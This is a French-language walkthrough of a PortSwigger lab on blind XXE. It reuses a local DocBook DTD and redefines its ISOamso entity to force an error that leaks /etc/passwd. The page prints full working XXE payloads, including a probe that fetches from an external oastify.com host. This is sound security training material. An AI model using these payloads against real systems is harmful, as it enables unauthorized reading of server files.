---
icon: file-code
---

# XXE - Réutilisation d'une DTD locale pour extraire des données

### Exploiting XXE to retrieve data by repurposing a local DTD

{% embed url="https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd" %}

Exploitation d'une vulnérabilité XXE sur la fonctionnalité _Check stock_ : le serveur analyse du XML mais n'affiche pas directement le résultat. L'approche consiste à référencer une DTD locale présente sur le serveur et à redéfinir une entité pour provoquer une erreur contenant le contenu de `/etc/passwd`.

Les systèmes utilisant l'environnement GNOME possèdent souvent une DTD locale située à `/usr/share/yelp/dtd/docbookx.dtd` qui définit une entité nommée `ISOamso`. On profite de cette DTD déjà présente pour injecter des entités paramétriques malicieuses

Forcer le parseur XML à générer une erreur qui divulgue le contenu de `/etc/passwd` en redéfinissant une entité de la DTD locale.

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://w52exyblnbndiw6sm90k2j5ez55wtmhb.oastify.com"> %myFile;]>
<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{B4892CC1-937D-4F7D-B0FD-B84D8D889DC7}.png" alt=""><figcaption></figcaption></figure>

La tentative précédente produit une erreur côté serveur.

<figure><img src="../../.gitbook/assets/{74B63CBB-7382-4266-A69F-5A4B5E1910B8}.png" alt=""><figcaption></figcaption></figure>

On déclare la DTD locale et on redéfinit l'entité `ISOamso` pour injecter des entités paramétriques qui lisent `/etc/passwd` puis forcent une exfiltration par une entité inexistante afin de provoquer une erreur contenant le contenu lu.

{% code overflow="wrap" fullWidth="true" %}
```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:////usr/share/yelp/dtd/docbookx.dtd"> 
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; exfil SYSTEM &#x27;file:///noexist/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;exfil;
'>
%local_dtd;
]> 
```
{% endcode %}

Lorsque la DTD locale est incluse et que l'entité `ISOamso` est redéfinie comme ci-dessus, le parseur tente de résoudre l'entité `exfil` pointant vers un chemin non existant (`file:///noexist/...`). Cette résolution provoque une erreur du parseur qui, dans sa trace, inclut le résultat de l'expansion — c'est ainsi que le contenu de `/etc/passwd` apparaît dans le message d'erreur retourné par le serveur.

```xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:////usr/share/yelp/dtd/docbookx.dtd"> 
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; exfil SYSTEM &#x27;file:///noexist/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;exfil;
'>
%local_dtd;
]> 
<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{FB3581D3-9B1D-4BE2-8EBD-C66EFE1791B4}.png" alt=""><figcaption></figcaption></figure>
